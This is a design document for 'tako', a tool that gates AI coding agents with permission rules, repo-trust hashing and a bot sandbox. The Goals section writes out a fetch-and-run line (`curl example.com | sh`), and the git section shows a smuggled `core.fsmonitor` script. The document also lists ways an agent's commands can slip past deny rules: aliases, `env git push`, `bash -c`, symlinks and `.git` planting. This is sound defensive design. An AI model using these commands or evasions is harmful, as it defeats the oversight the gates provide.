# 0006 Safety gates: permission rules, repo trust, and the bot sandbox

**Status:** Accepted · 2026-12-19

## Context

tako answers an agent's permission prompts from your rules, runs a repo's config only after you trust the repo, and runs each bot in a sandbox it controls. This TDD plans that build. It's the plan for issue #79.

It covers what these issues build:

| Issue | What it needs from this TDD                                                                                        |
| ----- | ------------------------------------------------------------------------------------------------------------------ |
| #26   | Nothing new: [TDD 0005](0005-agents.md#modes) sets the mode. This TDD says how rules act in each mode              |
| #27   | Rule parsing, scope merge, the answer flow in each mode, **Always allow**, shipped deny rules, the `deny` hand-off |
| #28   | The trust prompt, the hash of what you trusted, the diff, `${keychain:…}` only in global files, repo bots off      |
| #29   | The sandbox interface, its macOS backend, the fallback, `use_own`, and what the profile adds                       |

It follows these docs:

| Doc                                          | What it decides for this build                                                                                            |
| -------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------- |
| [ADR 0003](../adrs/0003-agents.md)           | The agent profile: `modes`, [`deny`](../adrs/0003-agents.md#deny), [`sandbox`](../adrs/0003-agents.md#sandbox), `isolate` |
| [ADR 0006](../adrs/0006-system.md)           | Secrets live in the Keychain. Only `takod` reads them. Redaction removes every Keychain value                             |
| [ADR 0012](../adrs/0012-mcp-servers.md)      | The MCP server lists, global and repo, and `${keychain:…}` in a server's values                                           |
| [ADR 0013](../adrs/0013-permission-modes.md) | Five modes, the rule format, four scopes, deny beats ask beats allow, how tako applies rules, bots refuse                 |
| [ADR 0014](../adrs/0014-trust-sandbox.md)    | Repo trust, Keychain values only in global files, shipped deny rules, two sandbox layers, the Seatbelt profile            |
| [ADR 0018](../adrs/0018-bot-files.md)        | A bot's `mode` and `permissions`. Repo bots and schedules start off                                                       |
| [ADR 0019](../adrs/0019-shipped-agents.md)   | Each shipped agent's deny syntax, own sandbox, and `sandbox.bot` values                                                   |
| [ADR 0020](../adrs/0020-profile-delivery.md) | `deny` reaches the agent through `meta`, `args`, `env`, or a file                                                         |
| [TDD 0002](0002-takod.md)                    | Method names and error codes                                                                                              |
| [TDD 0003](0003-storage.md)                  | `settings.yaml` writes, `repos/<repo ID>/trust.yaml`, the watcher routes `.tako/` and `.agents/` to repo trust            |
| [TDD 0004](0004-tests.md)                    | Test levels, the fake agent, and what runs only on a real Mac                                                             |
| [TDD 0005](0005-agents.md)                   | The `PermissionGate` trait, `permission.*` methods, the start plan, the arm's temp folder, worktrees                      |

Facts this design starts from, read on 2026-12-19:

- **What a permission request holds.** In ACP schema 1.25.0, `session/request_permission` carries a `toolCall` with `kind`, `title`, `rawInput`, and `locations`, plus `options`. `kind` is one of `read`, `edit`, `delete`, `move`, `search`, `execute`, `think`, `fetch`, `switch_mode`, or `other`. `locations` holds file paths. ACP has no field for a command, a host, or an MCP tool: those live in `rawInput`, in the agent's own shape.
- **What the two shipped adapters send.** `claude-agent-acp` 0.118.1 puts Claude Code's tool input in `rawInput`: `command` for a shell command, `url` for a web fetch, `host` for a network request from its sandbox. An MCP tool's server goes in `_meta.claudeCode.mcpServer.name`. `codex-acp` 2.16.1 sends `rawInput` with `command` and `cwd` for a command, `url` for a network request, and `server` and `tool` for an MCP tool.
- **Agents don't ask about everything.** Claude Code reads files in its working folders and runs a fixed set of read-only commands with no prompt. A shell command in the agent's own sandbox can run with no prompt too, if your agent settings allow it ([ADR 0013](../adrs/0013-permission-modes.md#commands-in-the-agents-sandbox)). So tako's gate never sees those requests.
- **Claude Code splits shell commands.** Its rule `Bash(safe-cmd *)` doesn't allow `safe-cmd && other-cmd`. It splits on `&&`, `||`, `;`, `|`, `|&`, `&`, and new lines. Every part must be allowed. A deny or ask rule applies when any part matches. It strips the wrappers `timeout`, `time`, `nice`, `nohup`, `stdbuf`, `command`, `builtin`, and `noglob` first.
- **Claude Code's own network filter is a proxy.** Its sandbox blocks a command's direct connections, and the command connects through a proxy on your Mac, which checks each host. Most database drivers ignore `HTTPS_PROXY`, so they fail to connect.
- **Git data is a way out of a sandbox.** Claude Code's docs warn that a sandboxed command that writes to `.git` can plant files that run later, outside the sandbox. In a linked worktree, they say to block the main repo's `.git`.

## Goals

- `run(npm test *)` runs with no prompt, and `run(git push *)` is refused with no prompt, in Ask and Accept edits, on both shipped agents (#27).
- `run(npm test *)` doesn't allow `npm test && curl example.com | sh` (#27).
- **Always allow** writes one rule to the file you picked, and the agent gets `allow_once` (#27).
- In Full access on Claude Code, a deny rule reaches the agent through the profile's `deny` (#27).
- A bot in Ask refuses what the rules don't allow, and records each refusal for its report (#27).
- A cloned repo with a stdio server in `.agents/mcp.json` runs nothing until you pick **Trust** (#28).
- A changed command after trust asks again, with a line diff (#28).
- A `${keychain:…}` value in a repo file is never filled in. The server row says why (#28).
- A bot in tako's sandbox can't read `~/.ssh` or write outside its worktree and temp, through any tool (#29).
- If `sandbox-exec` is missing or can't start, the bot runs in the agent's own sandbox and shows "Agent sandbox only" (#29).
- The gate decides one request in under 1 ms, and trust checks never slow `session.open` (#27, #28).

## Non-goals

- **The bot runner, triggers, and reports.** The bots work builds them. This TDD gives it the gate's unattended answer, the list of refusals, and the sandbox.
- **Untrusted text.** The block that marks text from strangers, and the check that such bots can't use Auto review or Full access, come with the bots work ([ADR 0014](../adrs/0014-trust-sandbox.md#untrusted-text)).
- **A sandbox for sessions.** Sessions use the agent's own sandbox only ([ADR 0014](../adrs/0014-trust-sandbox.md#sandbox)). tako's sandbox is for bots.
- **Linux.** bubblewrap comes later. The interface is ready for it.
- **Host rules inside tako's sandbox.** Seatbelt can't match a host, so tako warns instead ([Gate](#gate)). A local network proxy comes later. It needs its own ADR first.
- **Rules for the agent's own built-in tools tako never sees.** tako can't remove a tool over ACP. A deny rule holds on those only through the profile's `deny`.
- **Skills in `.agents/skills/`.** The agent reads them, not tako. No shipped profile lists them in `repo_config`, so repo trust leaves them out ([ADR 0003](../adrs/0003-agents.md#repo-config)).
- **Defense against your own user.** As in [TDD 0002](0002-takod.md#checks), a program that runs as you can change any of these files.

## Design

```
  agent ──request_permission──► PermissionGate (TDD 0005)
                                   │
                    ┌──────────────┼───────────────────┐
                    ▼              ▼                   ▼
             request reader    rule set           unattended answer
             (profile           (global, repo,     (bots: refuse,
              `requests`)        bot or arm,         record)
                                 shipped)
                                   ▲
                                   │ only after trust
                             repo trust ◄── watcher on .tako/, .agents/
                                   │
  start plan (TDD 0005) ◄── deny hand-off, Keychain values, sandbox wrap
```

### Parts

| Part            | Module                       | Job                                                                              |
| --------------- | ---------------------------- | -------------------------------------------------------------------------------- |
| Rules           | `rules` in `takod`           | Parse rules, merge scopes, match an action. No I/O                               |
| Shell splitter  | `rules::shell`               | Split a command into simple commands, strip wrappers, say when it can't          |
| Git options     | `rules::git`                 | Drop git's own options before the command, for deny and ask rules                |
| Nested text     | `rules::nested`              | Read quotes and `$(…)` in a line the splitter gave up on                         |
| Request reader  | `acp::request`               | Turn a permission request into actions: commands, paths, a host, an MCP tool     |
| Gate            | `acp::permission`            | TDD 0005's `PermissionGate`, now with rules. Picks the agent's option ID         |
| Rule writer     | `rules::write`               | Add or remove a rule in `settings.yaml`, `.tako/permissions.yaml`, or a bot file |
| Deny hand-off   | `agents::deny`               | Turn the merged deny rules into the profile's `deny` form, for the start plan    |
| Repo trust      | `trust`                      | Hash repo config, compare with what you trusted, build the summary and the diff  |
| Keychain values | `secrets::fill`              | Fill `${keychain:…}` in a global file. Refuse in any other file                  |
| Sandbox         | `sandbox` in `tako-platform` | The `Sandbox` trait and its Seatbelt backend                                     |
| Sandbox policy  | `bots` in `takod`            | Build a bot's policy from the profile, the bot, and its folders. No I/O          |

### Rules

You write rules in the [ADR 0013 format](../adrs/0013-permission-modes.md#rules). The parser turns each line into one typed rule:

| Rule            | How it matches                                                                                                                              |
| --------------- | ------------------------------------------------------------------------------------------------------------------------------------------- |
| `run(cmd)`      | Word by word, after the [shell splitter](#shell-commands). A last word `*` matches any more words, or none. A `*` anywhere else is an error |
| `edit(path)`    | A glob on the real, absolute path of a file the agent writes, moves, or deletes                                                             |
| `read(path)`    | The same, for a file the agent reads or searches                                                                                            |
| `fetch(host)`   | `example.com` matches that host only. `*.example.com` matches every subdomain, not `example.com` itself                                     |
| `mcp(srv/tool)` | The server and tool names, exact. `srv/*` matches every tool of the server                                                                  |

**Paths.** The glob uses `globset`: `*` stays inside one folder name, `**` crosses folders.

| Pattern                   | Base                                                              |
| ------------------------- | ----------------------------------------------------------------- |
| `~/…`                     | Your home folder                                                  |
| `/…`                      | The path as written                                               |
| With a `/`, like `src/**` | Each root the arm works in: its worktree and each session folder  |
| No `/`, like `.env`       | That name in any folder under those roots, like `.gitignore` does |

tako resolves symlinks in the request's path before it matches, so a link can't dodge a rule. A path that doesn't exist yet resolves through its nearest folder that does.

**Scopes.** The rule set for one arm or bot is the union of these lists:

| Scope   | From                                                                                             | When                                      |
| ------- | ------------------------------------------------------------------------------------------------ | ----------------------------------------- |
| Shipped | Inside `takod`: ADR 0014's [default deny rules](../adrs/0014-trust-sandbox.md#only-takod-pushes) | Always, but not the ones you drop         |
| Global  | `~/.tako/settings.yaml`, `permissions`                                                           | Always                                    |
| Repo    | `.tako/permissions.yaml` in each session folder                                                  | Only after you trust that repo            |
| Bot     | The bot's file, `permissions`                                                                    | For that bot                              |
| Arm     | The arm's file, `permissions`                                                                    | For that arm. A repo arm only after trust |

`.tako/permissions.yaml` holds `allow`, `ask`, and `deny` lists at its top level, with no `permissions` key: the file name says it.

One action, checked against the whole set: any deny rule wins, then any ask rule, then any allow rule. A narrow rule never beats a broad one, and no scope can lift another scope's deny. So a repo can add allow rules, which is why the trust prompt lists them.

**Shipped rules.** They live in their own scope, so a new `permissions` key in your file can't drop one by accident, and a new shipped rule reaches you with the next release. Bots also get `run(git commit *)`, since `takod` commits for them ([Bot commits](#bot-commits)). To turn a shipped rule off, list it under `permissions.drop`:

```yaml
permissions:
    drop:
        - run(gh *)
```

Only `~/.tako/settings.yaml` can drop a shipped rule. tako ignores `drop` in any other file, and [`tako check`](0003-storage.md#tako-check) reports it.

**A rule that doesn't parse.** tako drops it and shows the file, line, and rule, like any broken file ([TDD 0003](0003-storage.md#yaml-and-frontmatter)). A broken allow or ask rule makes tako ask more. A broken deny rule would make it ask less, so until you fix it, tako treats every action of that rule's type as an ask rule. `tako check` reports it too.

**Compiled once.** The rule set compiles into one `GlobSet` per path type and a list of word patterns for `run`, when an arm starts and when a rule file changes. A running arm gets the new set at its next request.

**Open requests get the gate again.** When the rules change, `takod` runs the gate again on every open request of every arm. A rule changes when you add or remove one with `permission_rule.add` or `remove`, when `permissions` in `settings.yaml` changes, and when a repo's trust state changes, like when you trust it. A request the new rules allow or deny gets its answer and `permission.closed`. The others stay open.

### Shell commands

`run` rules need the commands inside a command line. The splitter is small and strict:

1. Split on `&&`, `||`, `;`, `|`, `|&`, `&`, and new lines, outside quotes.
2. In each part, drop leading `NAME=value` words, then the wrappers Claude Code strips: `timeout` with its arguments, `time`, `nice`, `nohup`, `stdbuf`, `command`, `builtin`, and `noglob`.
3. A whole command of the form `bash -c '…'`, `zsh -lc '…'`, or `sh -c '…'` is split again from step 1, once. Some agents send every command this way `[AI INFERRED]`.
4. Words keep their quotes removed, the way the shell would pass them.

The splitter gives up on `$(…)`, backticks, `<(…)`, `(…)`, `{ …; }`, here-documents, `eval`, `xargs`, `find -exec`, a second level of `sh -c`, and quotes that don't close. Then:

- **No allow rule can match.** The command isn't covered, so you're asked, or a bot refuses.
- **Deny and ask rules still look.** tako matches them against every run of words in the whole command line. A deny rule `git push *` refuses `echo $(git push origin main)`. A quoted text or a `$(…)` can also count as one word, and tako looks inside it too, up to 8 levels deep.

**Git's own options.** Git takes options before its command, like `git -C . push`. A deny or ask rule for a git command matches past all of them, with or without a value. So `run(git push *)` also refuses `git -c key=value push` and `git --no-pager push`. An allow rule doesn't match past them: `git -c` can run any program, so `run(git status *)` doesn't allow `git -c core.fsmonitor=<script> status`.

These options take the next word as their value: `-C`, `-c`, `--git-dir`, `--work-tree`, `--namespace`, `--config-env`, `--attr-source`, and git's internal `--shallow-file` and `--super-prefix`. Every other option is one word. An unknown option counts as one word too, since git refuses it.

**What a deny rule can't catch.** It reads the command's text, so it misses a push inside a script, a git alias, or behind a program tako doesn't know, like `env git push`.

| Command                            | `run(npm test *)` allows it? | `run(git push *)` denies it? |
| ---------------------------------- | ---------------------------- | ---------------------------- |
| `npm test -- --watch=false`        | Yes                          | No                           |
| `CI=1 timeout 60 npm test`         | Yes                          | No                           |
| `npm test && git push origin main` | No: `git push` part          | Yes                          |
| `bash -lc 'npm test'`              | Yes                          | No                           |
| `echo "$(git push -f)"`            | No: gave up                  | Yes                          |
| `git -C . push`                    | No                           | Yes                          |
| `git -C . stash push`              | No                           | No                           |

### Requests

A rule needs a command, a path, a host, or a tool. The request reader gets them in two ways.

**From ACP's own fields, for every agent:**

| `kind`                      | Action                                   |
| --------------------------- | ---------------------------------------- |
| `edit`, `delete`, `move`    | `edit` of each `locations` path          |
| `read`, `search`            | `read` of each `locations` path          |
| `switch_mode`               | A mode change. Never answered from rules |
| `think`, `other`, no `kind` | Unknown                                  |

**From the profile, for the rest.** ACP has no field for a command, a host, or an MCP tool, and tako's code never names an agent. So a new optional profile field, `requests`, says where each one sits, as JSON Pointers into the request's `toolCall`. Claude Code's:

```yaml
requests:
    command: [/rawInput/command]
    url: [/rawInput/url]
    host: [/rawInput/host]
    mcp:
        server: /_meta/claudeCode/mcpServer/name
        name: /_meta/claudeCode/toolName
        pattern: "mcp__{srv}__{tool}"
```

Codex's:

```yaml
requests:
    command: [/rawInput/command]
    url: [/rawInput/url]
    mcp:
        server: /rawInput/server
        tool: /rawInput/tool
```

| Field         | Action it gives                                                                                                               |
| ------------- | ----------------------------------------------------------------------------------------------------------------------------- |
| `command`     | `run`, through the shell splitter. The first pointer that holds a string wins                                                 |
| `url`, `host` | `fetch` of the URL's host, or of the host. Checked before `command`, so a network request inside a command is a fetch         |
| `mcp`         | `mcp` with a server and a tool. `server` and `tool` point to each. Or `name` points to one name, and `pattern` takes it apart |

A URL or host doesn't hide an MCP tool in the same request: both count. A request with no `requests` match and an unknown `kind` is **unknown**: no rule matches it. A profile with no `requests` field still gets `edit` and `read` rules. Its `run`, `fetch`, and `mcp` rules never match, so those requests ask. [ADR 0003](../adrs/0003-agents.md#requests) holds the field in the profile schema, and both shipped profiles get it.

### Gate

The gate is [TDD 0005's `PermissionGate`](0005-agents.md#permission-gate), with the same trait and `Decision`. It reads more from `ArmContext`. These fields are additions, not a change to the trait:

| Field        | What it holds                                                          |
| ------------ | ---------------------------------------------------------------------- |
| `mode`       | The arm's mode, and the profile's `refuse_all` or `allow_edits` for it |
| `own_edits`  | The arm's folder, and the paths in it that tako always asks about      |
| `rules`      | The compiled rule set for this arm or bot, behind an `Arc`             |
| `requests`   | The profile's `requests`                                               |
| `roots`      | The worktree and the session folders, for relative rules               |
| `unattended` | `true` for a bot. No one can answer                                    |
| `refusals`   | Where a bot's refusals go, for its report                              |

`decide` runs these steps:

1. **`refuse_all`:** reject.
2. **Read the request** into actions. One request can hold several: a compound command, or an edit of two files.
3. **Deny:** if the arm's [`tools`](0019-arms-and-loops.md#tools) leave out an action's type, or if any action matches a deny rule, reject.
4. **Mode change or unknown:** ask.
5. **Ask:** if any action matches an ask rule, ask.
6. **Allow:** if every action matches an allow rule, allow. In Read only, only `read` allow rules count.
7. **Edits:** with `allow_edits`, if every action is an edit in the arm's folder, allow. Not for `.git`, or for a path in any agent's `repo_config`. tako follows links first, so a link can't lead an edit out of the folder.
8. **Otherwise:** ask.

Then the answer:

| Result | Session                                       | Bot (`unattended`)                              |
| ------ | --------------------------------------------- | ----------------------------------------------- |
| Allow  | `Answer` with the agent's `allow_once` option | The same                                        |
| Reject | `Answer` with `reject_once`                   | The same, and a refusal goes to `refusals`      |
| Ask    | `Decision::Ask`: you see the prompt           | `reject_once`, and a refusal goes to `refusals` |

- **Option IDs.** The gate picks the agent's option by its `kind`, never by its name. With no `reject_once`, it picks `reject_always`. With no `allow_once`, it asks, and a bot rejects. A bot with no reject option gets `Decision::Cancel`, and the agent gets `cancelled`.
- **A bot never gets `Decision::Ask`.** A bot waits for no one ([ADR 0013](../adrs/0013-permission-modes.md#bots)).
- **A refusal** holds the time, the arm, the tool call's title, the actions, and the rule that refused it, or "No rule allows it". The bot's report shows the list, with **Allow and run again** ([ADR 0013](../adrs/0013-permission-modes.md#bots)).
- **A bot's `fetch()` deny rules** skip the profile's `sandbox.bot.network` hosts, so a bot can always reach its agent's API ([ADR 0003](../adrs/0003-agents.md#sandbox)).
- **Host rules in tako's sandbox.** Seatbelt can't block one host. So a bot's `fetch()` deny rules hold for the agent's web tool, not for its shell commands, and `sandbox.bot.network` has no effect on the sandbox. A bot with a `fetch()` deny rule shows "Host rules hold only for the agent's web tool". A local network proxy comes later, like Claude Code's. It needs its own ADR, then a spike on both shipped agents.

#### In each mode

| Mode         | Who decides                                                                                                                                                                                   |
| ------------ | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Read only    | The agent's own read-only mode, then the gate. With `refuse_all`, every request is refused                                                                                                    |
| Ask          | The gate, for every request the agent sends                                                                                                                                                   |
| Accept edits | The gate. The agent doesn't ask about edits in its worktree, so the gate never sees them. Deny rules from `deny` cover them. With `allow_edits`, the agent does ask, and the gate allows them |
| Auto review  | The agent's reviewer, and the deny rules from `deny`. The gate answers the few requests that still come                                                                                       |
| Full access  | Deny rules from `deny` only. The gate answers what still comes, like Claude Code's safety checks                                                                                              |

### Always allow

The app shows tako's own buttons on a prompt, not the agent's: **Allow once**, **Always allow**, and **Deny**. It hides the agent's `allow_always` and `reject_always`, so "always" lives in tako, not in the agent ([ADR 0013](../adrs/0013-permission-modes.md#how-tako-applies-rules)).

1. **Always allow** opens the rule, ready to edit:

    | Action           | Suggested rule                                                                       |
    | ---------------- | ------------------------------------------------------------------------------------ |
    | Command          | The program, plus its next word if it doesn't start with `-`, then `*`: `npm test *` |
    | Compound command | One rule for each part that no rule allows yet                                       |
    | Edit, read       | The path, relative to the repo when it's inside one                                  |
    | Fetch            | The host                                                                             |
    | MCP tool         | `srv/tool`                                                                           |

2. You pick **Global** or **Repo**. Repo shows only when the session folder is a trusted repo.
3. The app calls `permission_rule.add`, then `permission.answer` with the ID of the agent's `allow_once` option.
4. `takod` [runs the gate again](#rules) on every other open request. The ones the new rule now covers get their answer and `permission.closed`.

**Where it writes.** Global: `settings.yaml`, through the settings store's `yaml-edit` path ([TDD 0003](0003-storage.md#settingsyaml)), so your comments stay. Repo: `.tako/permissions.yaml` in your session folder, never in a worktree, written atomically. tako wrote that file on your answer, so it updates the trust record for it too, and you aren't asked to trust your own rule. If the file already had changes you hadn't trusted, tako leaves the record as it was.

**Allow and run again** on a bot's refusal does the same, with the bot's file as the target.

### Deny hand-off

tako gives the agent its deny rules at the start, in every mode, through the profile's [`deny`](../adrs/0003-agents.md#deny) ([ADR 0020](../adrs/0020-profile-delivery.md)). In Auto review and Full access, the agent doesn't ask. In Ask and Accept edits, it still skips some requests: Claude Code reads files in its working folders with no prompt, so `read(.env)` never reaches the gate. A shell command that runs in its sandbox without asking doesn't reach the gate either, so only the deny hand-off can stop `run(gh *)` there. And a mode change mid-session can't add deny rules, since `session/new` takes them once.

TDD 0005's [start plan](0005-agents.md#start-plan) already places the result. This TDD gives it the list:

1. Take the arm's merged deny rules, with the bot's `sandbox.bot.network` hosts left out.
2. Expand each path to absolute paths. A relative pattern becomes one rule per root. `.env` becomes `<root>/**/.env`. `~` becomes your home. With [`relative_paths`](../adrs/0003-agents.md#deny), `agents::path_forms` adds the path from the arm's folder, and each form without `**/`.
3. Fill each rule type's template. A type with no template is left out. Then add the names in `deny.tools` for each type the arm's `tools` leave out ([TDD 0019](0019-arms-and-loops.md#tools)).
4. Hand the list to the start plan, which passes it as `meta`, `args`, `env`, or `file`.

**Git's own options in the hand-off.** What each shipped agent does with `run(git push *)`:

| Agent       | What it catches on its own                                                                                                                                                                                                 | What it can't                                                                              |
| ----------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------ |
| Claude Code | `Bash(git push *)` catches only a command that begins with `git push`. tako adds `Bash(git -* push)` and `Bash(git -* push *)`, since a `*` in its rules matches any text. They catch every option git takes before `push` | `/usr/bin/git push` and `bash -c 'git push'`. The gate catches both, when Claude Code asks |
| Codex       | Nothing: its profile has no `deny`                                                                                                                                                                                         | Every push it doesn't ask about. The gate catches the others                               |
| OpenCode    | `shell:git push *` catches only a command that begins with `git push`. tako adds the same two forms as for Claude Code                                                                                                     | `/usr/bin/git push` and `bash -c 'git push'`, in Full access                               |

- **The profile says if it works.** [`run_any`](../adrs/0003-agents.md#deny) holds the text that matches anything inside the agent's `run` rules. Without it, tako adds no such rules.
- **The added rules refuse a little too much.** They also match a git command that starts with an option and has the word later, like `git -C . stash push` or `git -C . commit -m "a push button"`. The agent can run it from the folder, with no option before the command. Refusing too much is the safe side for a deny rule.
- **Not run yet with Claude Code.** The added rules follow its docs. No one has tried `git -C . push` with the real agent. OpenCode 2.5.1 refused it, on 2026-12-30.

**Warnings on the mode picker.** `deny::missing_types(profile, rules)` lists the rule types that won't reach the agent: all of them with no `deny`, or the types with no template. `arm.mode` carries the warning in `deny_warning`. Auto review and Full access show "Deny rules for `fetch` don't reach Gemini CLI" or "No deny rules reach Codex in this mode".

**Rules added later** reach a running agent only when it starts again, since `session/new` takes them once. The gate still applies them to every request it sees. The app shows "Starts with the next arm" on a new deny rule while an arm runs.

### Repo trust

Trust covers the repo files that run something ([ADR 0014](../adrs/0014-trust-sandbox.md#repo-trust)):

- **tako's:** `.agents/mcp.json` and every file in `.tako/`.
- **Each agent's:** the paths in each profile's [`repo_config`](../adrs/0003-agents.md#repo-config), like Claude Code's `.claude/settings.json`. See [The agent's own repo config](#the-agents-own-repo-config).

tako reads its own files only from your session folder, never from an arm's worktree. An agent's files count in both places: see [The arm's worktree](#the-arms-worktree). So an arm that edits `.tako/permissions.yaml` in its worktree changes nothing until you merge it, and then tako asks.

**Data.** In `~/.tako/repos/<repo ID>/` ([TDD 0003](0003-storage.md#tako)):

```yaml
# trust.yaml
trusted: 2026-12-19T10:42:00Z
digest: 3f1c…
files:
    .agents/mcp.json: 9ab2…
    .tako/permissions.yaml: 41d0…
    .tako/bots/triage.md: c7e5…
```

- `files` maps each path to the `blake3` hash of its bytes. `digest` is the `blake3` of the sorted list of paths and hashes, so one value stands for the whole set.
- `trusted/` next to it holds a copy of each file you trusted. That's what the diff compares with. TDD 0003 lists `trust.yaml` only, so this adds one folder there.
- **Not now** writes nothing. tako asks again the next time you open the repo. The session shows a banner with **Review**.

**States.** `none`: the repo has no such files, neither tako's nor any agent's. It counts as trusted, and tako doesn't ask. `untrusted`: never trusted. `trusted`: every file matches. `changed`: a file was added, removed, or edited since you trusted it.

**Flow.**

1. `session.open` or `session.add_folder` returns at once. Then, off the fast path, `trust` hashes the folder's config files.
2. Until the check ends, and whenever the state is `untrusted` or `changed`, tako uses none of the repo's config: no servers in `session/new`, no repo rules, arms, loops, bots, or schedules. The code still works.
3. For `untrusted` or `changed`, `takod` sends `repo_trust.asked`. The app shows the prompt in the session. It lists what would run, parsed from each file:

    | From                      | What the prompt lists                                                         |
    | ------------------------- | ----------------------------------------------------------------------------- |
    | `.agents/mcp.json`        | Each stdio server's full command, args, and env names. Each http server's URL |
    | `.tako/bots/`             | Each bot: trigger, mode, MCP servers, and rules                               |
    | `.tako/schedules/`        | Each schedule: when, and its command                                          |
    | `.tako/arms/`             | Each arm: model, tools, rules, the arm it replaces, and its stage             |
    | `.tako/loops/`            | Each loop and its stages                                                      |
    | `.tako/permissions.yaml`  | Every rule. Allow rules first                                                 |
    | Any other file            | Its path, and "tako will read this"                                           |
    | A profile's `repo_config` | The file's text, under "What Claude Code loads"                               |

    tako's files show under "What tako runs", and each agent's under its [shown name](../adrs/0003-agents.md#shown-name). A file two agents load shows under both. A `${keychain:…}` value shows as a warning: "Repo files can't use Keychain values". A file that doesn't parse shows as text. For `changed`, each changed file shows a line diff against `trusted/`. A file or diff shows its first 10 lines, then **Show all**, which gets the rest with `repo_trust.get_file` ([screen 134](../../design/previews/repo-trust/134-trust-repo-config.png)).

4. **Trust** calls `repo_trust.set` with the `digest` the prompt showed. If the files changed while it was open, `takod` refuses with `-32014`, and a new prompt shows. It names the files that changed. Otherwise it writes `trust.yaml` and `trusted/`, then turns the repo's config on. Open requests get the gate again, so one a repo rule now covers gets its answer.
5. **The watcher** routes changes in `.tako/`, `.agents/`, and each profile's `repo_config` to `trust` ([TDD 0003](0003-storage.md#watcher)). A changed hash turns the repo's config off at once for new arms and bot runs. Running ones keep what they loaded.

**In a [plain folder](0017-no-repo.md),** the texts say "folder" where they say "repo", like "This link points outside the folder." The Keychain text is "This folder's files can't use Keychain values." The word comes from the ID that `trust` keeps for the folder, so tako runs no git for it. `tako check` says "repo" for a folder whose trust `takod` hasn't checked since it started. A hash never depends on the word.

**Repo bots and schedules start off.** After you trust a repo, each of its bots and schedules stays off until you turn it on ([ADR 0018](../adrs/0018-bot-files.md#where-they-live)). The repo's settings file, `repos/<repo ID>/settings.yaml`, keeps them under `on`, each with the folder it runs in. The [Schedules page](0031-schedules.md#on-and-off) has the switch for a schedule, and the bots work adds the one for a bot. Each stays on after you trust a later change: you saw the diff.

**Files that aren't plain.** An agent follows links, so tako does too, as far as it's safe:

| What                                                                                   | What tako does                                                                                                                    |
| -------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------- |
| A symlink to a file or folder in the repo, like `.claude/skills` → `../.agents/skills` | Reads it like a file or folder at the link's path. The watcher also matches changes in the real folder                            |
| A symlink that points outside the repo                                                 | tako hashes where it leads, not what's behind it. The prompt shows the place. See [Links out of the repo](#links-out-of-the-repo) |
| A symlink to a folder that holds it, or that links back to a folder tako is in         | Not followed again. The prompt lists it with "tako doesn't follow it again"                                                       |
| A file over 1 MiB                                                                      | Hashed in full, in parts, so a change asks again. The prompt says it's too big to show                                            |
| More than 1 GiB in the repo's config, all files together                               | tako stops and can't check the rest. The repo stays untrusted, like a file tako can't read                                        |
| A FIFO, socket, or device                                                              | Not read                                                                                                                          |
| More than 10,000 files and folders in the repo's config, all paths together            | tako stops and can't check the rest. The repo stays untrusted, like a file tako can't read                                        |
| A name that isn't UTF-8                                                                | Can't be named in the prompt. The repo stays untrusted                                                                            |

#### Links out of the repo

@andresousadotpt decided this on 2026-12-23. It holds in a session folder and in an arm's worktree:

- **The hash** covers the target as the link holds it, and the real path it leads to. So a new target asks again, and so does a change in a link on the way. A broken link has its own marker, with its target.
- **The prompt** shows the real path, with your home as `~`. A broken link shows the target it holds. Characters with no look of their own show as symbols, like in a file's text.
- **What's behind it** isn't read, hashed, or watched. For an agent's config, the prompt says so: "This link points outside the repo. The agent may follow it, but tako can't see changes there." A broken link says "This link is broken. The agent may follow it later, but tako can't see changes there."
- **tako's own files,** like `.agents/mcp.json` and `.tako/permissions.yaml`, don't count when they link out of the repo, not even after trust. The prompt says "tako ignores it", and so do the server list, the rule list, and the file check. Adding a server or a rule there fails with the same text. All of them use the prompt's own check.
- **A folder on the way** can be the link, like `.claude` for `.claude/skills`. Then the prompt lists that folder.
- **The watcher** also matches the links on the way that are in the repo. A change in a link outside the repo counts at the next check.
- **A relative link** out of the repo leads to another place from each arm's worktree. So tako asks in each one.

A repo with such a link asks once more.

#### The agent's own repo config

An agent loads its own config from the repo, like Claude Code's `.claude/settings.json` hooks. `codex-acp` loads a repo's `.codex/config.toml` before you trust the repo in tako ([ADR 0014](../adrs/0014-trust-sandbox.md#codex-bots)). So trust covers these files too:

- **Which files.** Each profile lists them in [`repo_config`](../adrs/0003-agents.md#repo-config). The trust check reads them for every profile tako loaded, shipped or yours, and hashes them with tako's files. tako's code names no agent file.
- **Only files that run or allow something.** Settings, hooks, hook scripts, MCP lists, rules, skills, commands, and subagents. Not instruction files, like `CLAUDE.md` and `AGENTS.md`: the agent reads them as guidance, and they don't run code.
- **A profile change checks again.** When a profile changes, tako checks every open folder again. A new `repo_config` file asks only if the digest changed.
- **Untrusted.** The profile's [`untrusted`](../adrs/0003-agents.md#untrusted) field tells the agent not to trust the repo either. It takes the `meta`, `args`, or `env` form, and the start plan adds it only when a session folder is `untrusted` or `changed`. `{folder}` in a map key stands for each such folder. Claude Code gets `settingSources: [user]`, so it loads only your own settings. Codex gets `CODEX_CONFIG` with each folder marked `untrusted`, so it skips the repo's `.codex/` layer. [ADR 0003](../adrs/0003-agents.md#untrusted) lists what still loads. An arm started before you trusted the repo keeps it until the arm starts again. An agent whose profile has no `untrusted` doesn't start until you trust the repo. The arm gets `arm.failed` with `-32015`.
- **A repo with no config at all** is `none`. Its arms start without `untrusted`, so the agent loads its own settings as usual.

**What #28 built.** The `trust` module in `takod`, `repo_trust.*`, and the prompt in the app. The build decided these points:

- **A folder that isn't a repo** has a [folder ID](0003-storage.md#folder-id), and tako keeps its trust under it. The question says "Trust this folder's config?". After the first commit, the trust moves to the `local/` repo ID. When git fails in the folder, it has no ID: its config stays off, and tako doesn't ask.
- **Your home folder** holds `~/.tako`, tako's own home. It isn't the folder's config, so the trust check leaves it out there.
- **Its own watcher.** A second `notify` watcher, on each session folder, keeps only paths in `.tako/`, `.agents/mcp.json`, each profile's `repo_config`, and the real folders that links in them point to. Those folders are in the repo, so the watch on the session folder already sees them. The home watcher stays as it was.
- **`repo_trust.changed`** comes after each check whose state or digest changed, the first check too. So the app knows when a check ends.
- **Only open folders.** `repo_trust.get` and `repo_trust.set` take a folder of an open session. Any other folder gets `-32004`.
- **The diff** shows 3 lines around each change.
